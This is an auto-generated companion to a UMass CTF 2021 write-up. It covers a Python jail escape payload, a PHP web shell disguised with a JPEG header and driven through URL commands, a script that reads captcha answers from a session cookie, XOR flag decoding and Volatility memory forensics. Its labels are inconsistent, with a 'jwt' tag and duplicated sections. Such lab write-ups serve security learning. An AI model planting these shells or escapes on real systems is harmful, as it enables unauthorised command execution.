# UMass CTF 2021

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-BDFF34F7709C5767`
> Repository: jesusgavancho/obsidian
> Original path: writeups/2021/umass/README.md
> Source: https://github.com/jesusgavancho/obsidian/blob/74b027cff8d3e1b8cc448ba8fbb89b87b24f6dfc/writeups/2021/umass/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `jwt`
**Platform:** Unknown
**Difficulty:** 

## Description

Join their discord server https://discord.gg/EhBJhbDcjc you can find the flag in the description of the general channel. Flag: <REDACTED_FLAG>

## Concept

Join their discord server https://discord.gg/EhBJhbDcjc you can find the flag in the description of the general channel. Flag: <REDACTED_FLAG>

## Objective

Reproduce the documented solution for UMass CTF 2021 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- ekrpat
- ekrpat (command 2)
- Hermit - Part 1
- PikCha

## Tools

netcat, python, strings, file, volatility

## Phases

### analysis: ekrpat

It is a python jail in which we only get one chance for input. The first garbled text is written using a dvorak keyboard mapped to qwerty. It is simply asking us to type 'dvorak' for the first prompt and our payload in the second. Flag: <REDACTED_FLAG>

```bash
nc {target_ip} 8083
Frg-k. xprt.b mf jre.! >ojal. ,cydrgy yd. d.nl ru .kanw .q.jw cmlrpyw rl.bw row p.aew ofoy.mw abe ,pcy.v Ucpoyw .by.p -ekrpat-v Frg ,cnn yd.b i.y abryd.p cblgy ,dcjd frg jab go. ypf yr xp.at rgy ru yd. hacnv
>>> dvorak
>>> __builtins__.__dict__['__IMPORT__'.lower()]('OS'.lower()).__dict__['SYSTEM'.lower()]('ls')
-snip-
flag
-snip-
```

### analysis: ekrpat (command 2)

It is a python jail in which we only get one chance for input. The first garbled text is written using a dvorak keyboard mapped to qwerty. It is simply asking us to type 'dvorak' for the first prompt and our payload in the second. Flag: <REDACTED_FLAG>

```bash
nc {target_ip} 8083
Frg-k. xprt.b mf jre.! >ojal. ,cydrgy yd. d.nl ru .kanw .q.jw cmlrpyw rl.bw row p.aew ofoy.mw abe ,pcy.v Ucpoyw .by.p -ekrpat-v Frg ,cnn yd.b i.y abryd.p cblgy ,dcjd frg jab go. ypf yr xp.at rgy ru yd. hacnv
>>> dvorak
>>> __builtins__.__dict__['__IMPORT__'.lower()]('OS'.lower()).__dict__['SYSTEM'.lower()]('cat flag')
<REDACTED_FLAG>
```

### analysis: Hermit - Part 1

We craft and upload a special file called shell.png: Then we simply go around the filesystem looking for the flag using the c param:

Documented artifact:
http://{target_ip}:8086/show.php?filename=oUVGBv&c=ls%20-l%20/home/hermit/
-r-------- 1 hermit hermit 42 Mar 26 02:50 /home/hermit/userflag.txt

http://{target_ip}:8086/show.php?filename=oUVGBv&c=cat%20/home/hermit/userflag.txt
<REDACTED_FLAG>

**Expected:** ÿØÿà
[pre]
&lt;?php passthru($_GET['c']); ?&gt;
[/pre]

### analysis: PikCha

In this challenge, we are given a link to a web page in which an image of four pokemons appears and we need to enter their pokemon index number in the text box below separated by spaces. Luckily for us, the answer is already given as part of the cookie we receive. I wrote a python script to automate this for us since there are 500 of such images that we need to successfully answer and decoding and going about it manually would take a lot of time. Flag: <REDACTED_FLAG>

```text
import requests
import base64
import re

s = requests.Session() 
r = s.get('http://{target_ip}:8084/')

for i in range(500):
    a = base64.b64decode(r.cookies['session'].split('.')[0] + '===').decode()
    f = re.findall('\[(.*)\]', a)[0]
    l = f.split(',')
    r = s.post('http://{target_ip}:8084/', data = {'guess': ' '.join(l)})
    print(r.text)
```

### analysis: easteregg

We get an ELF 64-bit binary. It is an adventure game. After decompiling it we see that there is a special input command "jhiezetfmvirlnjfbobk" which when inserted will set a variable to 1. When this variable is set, the following code will run: I wrote a simple python script to XOR the flag, instead of figuring out how to do it in the game: Flag: <REDACTED_FLAG>

Documented artifact:
else if ( !strcmp(s1, "jhiezetfmvirlnjfbobk") )
{
  JHIEZETFMVIRLNJFBOBK = 1;
}

**Expected:** we see that there is a special input command "jhiezetfmvirlnjfbobk" which when inserted will set a variable to 1.

### analysis: easteregg (command 2)

We get an ELF 64-bit binary. It is an adventure game. After decompiling it we see that there is a special input command "jhiezetfmvirlnjfbobk" which when inserted will set a variable to 1. When this variable is set, the following code will run: I wrote a simple python script to XOR the flag, instead of figuring out how to do it in the game: Flag: <REDACTED_FLAG>

Documented artifact:
if ( JHIEZETFMVIRLNJFBOBK )
{
  for ( i = 0; i <= 34; ++i )
    putchar(COJASZQHPZXKLAPHRHOK[i] ^ LHEIBZNXEKQSAPHHUWTQ[i]);
  putchar(10);
}

**Expected:** we see that there is a special input command "jhiezetfmvirlnjfbobk" which when inserted will set a variable to 1.

### analysis: easteregg (command 3)

We get an ELF 64-bit binary. It is an adventure game. After decompiling it we see that there is a special input command "jhiezetfmvirlnjfbobk" which when inserted will set a variable to 1. When this variable is set, the following code will run: I wrote a simple python script to XOR the flag, instead of figuring out how to do it in the game: Flag: <REDACTED_FLAG>

Documented artifact:
x = [ 0x12, 0x18, 0x08, 0x0A, 0x10, 0x37, 0x37, 0x66, 0x28,
        0x17, 0x78, 0x60, 0x67, 0x29, 0x18, 0x26, 0x7, 0x2B,
        0x37, 0x28, 0x0B, 0x35, 0x76, 0x37, 0x20, 0x11, 0x2F,
        0x37, 0x24, 0x64, 0x37, 0x2A, 0x7A, 0x3E, 0x35 ]
y = 'GUIYCLZVEHIPWBGOXHVFTGEVDNNDWWZHKGH'

s = ''
for i,j in zip(x,y):
    s += chr(i^ord(j))

print(s)

**Expected:** we see that there is a special input command "jhiezetfmvirlnjfbobk" which when inserted will set a variable to 1.

### analysis: notes

Here we get a memdump of some Windows machine. We determine the profile using volatility's imageinfo function: Then we take a screenshot: We see that notepad is open with a file passwords.txt so we'll dump notepad's process memory and see if we can find the flag there. Once we have the process dump, we can grep for the flag: Flag: <REDACTED_FLAG>

```bash
./volatility -f image.mem imageinfo
-snip-
Suggested Profile(s) : Win7SP1x64
-snip-
```

**Expected:** We see that notepad is open with a file passwords.

### analysis: notes (command 2)

Here we get a memdump of some Windows machine. We determine the profile using volatility's imageinfo function: Then we take a screenshot: We see that notepad is open with a file passwords.txt so we'll dump notepad's process memory and see if we can find the flag there. Once we have the process dump, we can grep for the flag: Flag: <REDACTED_FLAG>

```bash
./volatility -f image.mem  --profile=Win7SP1x64 --dump-dir . screenshot
```

**Expected:** We see that notepad is open with a file passwords.

### analysis: notes (command 3)

Here we get a memdump of some Windows machine. We determine the profile using volatility's imageinfo function: Then we take a screenshot: We see that notepad is open with a file passwords.txt so we'll dump notepad's process memory and see if we can find the flag there. Once we have the process dump, we can grep for the flag: Flag: <REDACTED_FLAG>

```bash
./volatility -f image.mem --profile=Win7SP1x64 pslist | grep notepad
0xfffffa8000dd0060 notepad.exe            2696   2288      4      309      1      0 2021-03-20 17:59:34 UTC+0000

./volatility -f image.mem --profile=Win7SP1x64 memdump --dump-dir . -p 2696
```

**Expected:** We see that notepad is open with a file passwords.

## Source

- Repository: `jesusgavancho/obsidian`
- Path: `writeups/2021/umass/README.md`
- Commit: `74b027cff8d3e1b8cc448ba8fbb89b87b24f6dfc`
- URL: https://github.com/jesusgavancho/obsidian/blob/74b027cff8d3e1b8cc448ba8fbb89b87b24f6dfc/writeups/2021/umass/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
